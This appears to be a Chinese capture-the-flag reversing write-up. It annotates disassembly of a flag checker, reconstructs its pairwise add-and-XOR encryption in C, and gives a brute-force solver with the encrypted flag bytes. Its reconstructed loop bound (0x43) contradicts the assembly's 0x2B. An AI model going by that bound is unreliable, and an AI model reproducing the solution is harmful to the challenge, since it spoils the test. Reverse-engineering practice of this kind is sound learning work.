mov     eax, 0
jmp     cs:off_4030 // scanf_gots
lea     rax, aOkLetSGo; "ok, let's go"
mov     rdi, rax
lea     rax, [rbp-40h]
mov     rdi, rax
leave
ret

push    rbp
mov     rbp, rsp
sub     rsp, 0F0h
mov     [rbp-0E8h], rdi
mov     rax, fs:28h
mov     [rbp-8], rax
xor     eax, eax
mov     dword ptr [rbp-0D4h], 0
cmp     dword ptr [rbp-0D4h], 2Bh ; '+'
jle     loc_1684
nop
mov     rax, [rbp-8]
sub     rax, fs:28h
jmp     cs:off_4018
mov     eax, [rbp-0D4h]
movsxd  rdx, eax
mov     rax, [rbp-0E8h]
add     rax, rdx
movzx   ecx, byte ptr [rax]
mov     eax, [rbp-0D4h]
cdqe
lea     rdx, [rax+1]
mov     rax, [rbp-0E8h]
add     rax, rdx
movzx   eax, byte ptr [rax]
add     eax, ecx
mov     [rbp-0D5h], al
mov     eax, [rbp-0D4h]
movsxd  rdx, eax
mov     rax, [rbp-0E8h]
add     rax, rdx
movzx   eax, byte ptr [rax]
mov     edx, [rbp-0D4h]
movsxd  rcx, edx
mov     rdx, [rbp-0E8h]
add     rdx, rcx
xor     al, [rbp-0D5h]
mov     [rdx], al
mov     eax, [rbp-0D4h]
cdqe
lea     rdx, [rax+1]
mov     rax, [rbp-0E8h]
add     rax, rdx
movzx   eax, byte ptr [rax]
mov     edx, [rbp-0D4h]
movsxd  rdx, edx
lea     rcx, [rdx+1]
mov     rdx, [rbp-0E8h]
add     rdx, rcx
xor     al, [rbp-0D5h]
mov     [rdx], al
add     dword ptr [rbp-0D4h], 2
cmp     dword ptr [rbp-0D4h], 2Bh ; '+'
jle     loc_1684
mov     eax, [rbp-0D4h]
lea     rax, [rbp-40h]
mov     rdi, rax
leave
ret

push    rbp
mov     rbp, rsp
sub     rsp, 0F0h
mov     [rbp-0E8h], rdi
mov     rax, fs:28h
mov     [rbp-8], rax
xor     eax, eax
mov     dword ptr [rbp-0D4h], 0
cmp     dword ptr [rbp-0D4h], 2Bh ; '+'
jle     loc_1A30
lea     rax, aRight; "Right"
mov     rdi, rax
jmp     cs:off_4008 // puts_got
mov     edi, 0
jmp     cs:off_4040 // strlen_got
lea     rax, aChecking; "checking..."
mov     rdi, rax
mov     eax, [rbp-0D4h]
add     eax, eax
mov     edi, eax
jmp     cs:off_4048 // sleep_got
mov     eax, [rbp-0D4h]
movsxd  rdx, eax
mov     rax, [rbp-0E8h]
add     rax, rdx
movzx   edx, byte ptr [rax]
mov     eax, [rbp-0D4h]
cdqe
lea     rcx, unk_4080 // enc_flag
movzx   eax, byte ptr [rax+rcx]
cmp     dl, al
jz      short loc_1BB2
lea     rax, aWrong; "Wrong!"
mov     rdi, rax
mov     edi, 1
add     dword ptr [rbp-0D4h], 1
cmp     dword ptr [rbp-0D4h], 2Bh ; '+'
jle     loc_1A30
lea     rax, aChecking; "checking..."
mov     eax, 0
mov     rdx, [rbp-8]
sub     rdx, fs:28h
jmp     cs:off_4018 // exit_got
leave
ret
```

这一部分是加密输入字符串的逻辑

```
push    rbp
mov     rbp, rsp
sub     rsp, 0F0h
mov     [rbp-0E8h], rdi
mov     rax, fs:28h
mov     [rbp-8], rax
xor     eax, eax
mov     dword ptr [rbp-0D4h], 0
cmp     dword ptr [rbp-0D4h], 2Bh  // for(int i=0; i<= 0x43; i++){}
jle     loc_1684
nop
mov     rax, [rbp-8]
sub     rax, fs:28h
jmp     cs:off_4018 // __stack_chk_fail

loc_1684:
mov     eax, [rbp-0D4h]
movsxd  rdx, eax                   // rdx = (int64_t)i
mov     rax, [rbp-0E8h]
add     rax, rdx                   // rax = inputstringAddr + i
movzx   ecx, byte ptr [rax]        // ecx = inputstring[i]
mov     eax, [rbp-0D4h]            // eax = i
cdqe
lea     rdx, [rax+1]               // rdx = i + 1
mov     rax, [rbp-0E8h]
add     rax, rdx                   // rax = inputstringAddr + i + 1
movzx   eax, byte ptr [rax]        // eax = inputstring[i + 1]
add     eax, ecx                   // eax = inputstring[i + 1] + inputstring[i]
mov     [rbp-0D5h], al             // save in [rbp-0D5h]
mov     eax, [rbp-0D4h]            // eax = i
movsxd  rdx, eax                   // rdx = (int64_t)eax
mov     rax, [rbp-0E8h]
add     rax, rdx                   // rax = inputstringAddr + i
movzx   eax, byte ptr [rax]        // eax = inputstring[i]
mov     edx, [rbp-0D4h]            // edx = i
movsxd  rcx, edx                   // rcx = (int64_t)edx
mov     rdx, [rbp-0E8h]            // rdx = inputstringAddr
add     rdx, rcx                   // rdx = inputstringAddr + i
xor     al, [rbp-0D5h]             // eax = inputstring[i] ^ [rbp-0D5h]
mov     [rdx], al                  // save in inputstring[i]
mov     eax, [rbp-0D4h]            // eax = i
cdqe
lea     rdx, [rax+1]               // rdx = i + 1
mov     rax, [rbp-0E8h]            // rax = inputstringAddr
add     rax, rdx                   // rax = inputstringAddr + i + 1
movzx   eax, byte ptr [rax]        // eax = inputstring[i + 1]
mov     edx, [rbp-0D4h]            // edx = i
movsxd  rdx, edx                   // rdx = (int64_t)edx
lea     rcx, [rdx+1]               // rcx = i + 1
mov     rdx, [rbp-0E8h]            // rdx = inputstringAddr
add     rdx, rcx                   // rdx = inputstringAddr + i + 1
xor     al, [rbp-0D5h]             // eax = inputstring[i + 1] ^ [rbp-0D5h]
mov     [rdx], al                  // save in inputstring[i + 1]
add     dword ptr [rbp-0D4h], 2    // i += 2
cmp     dword ptr [rbp-0D4h], 2Bh  // 比较 i 是否小于等于 43
jle     loc_1684
mov     eax, [rbp-0D4h]
lea     rax, [rbp-40h]
mov     rdi, rax
leave
ret
```

尝试写了一下，大概是这样一个结构，其实就是一个约束求解，爆破一下就好了

```
void enc(char* input) {
    int i = 0;
    char temp;

    while (i <= 0x43) {
        temp = input[i + 1] + input[i];
        input[i] ^= temp;
        input[i + 1] ^= temp;
        i += 2;
    }
}
```

exp

```
#include <stdio.h>
#include <string.h>

#define FLAG_LENGTH 44

unsigned char data[] = {
    0xBB, 0xBF, 0xB9, 0xBE, 0xC3, 0xCC, 0xCE, 0xDC, 0x9E, 0x8F,
    0x9D, 0x9B, 0xA7, 0x8C, 0xD7, 0x95, 0xB0, 0xAD, 0xBD, 0xB4,
    0x88, 0xAF, 0x92, 0xD0, 0xCF, 0xA1, 0xA3, 0x92, 0xB7, 0xB4,
    0xC9, 0x9E, 0x94, 0xA7, 0xAE, 0xF0, 0xA1, 0x99, 0xC0, 0xE3,
    0xB4, 0xB4, 0xBF, 0xE3
};

int main() {

    char flag[FLAG_LENGTH + 1] = { 0 };

    for (int i = 0; i < FLAG_LENGTH; i += 2) {
        for (int ch1 = 0; ch1 < 256; ++ch1) {
            for (int ch2 = 0; ch2 < 256; ++ch2) {
                if ((ch1 ^ (ch1 + ch2)) == data[i] && (ch2 ^ (ch1 + ch2)) == data[i + 1]) {
                    flag[i] = ch1;
                    flag[i + 1] = ch2;
                    break;
                }
            }
        }
    }

    printf("Flag: %s\n", flag);

    return 0;
}
```

Ciallo～(∠・ω< )⌒★
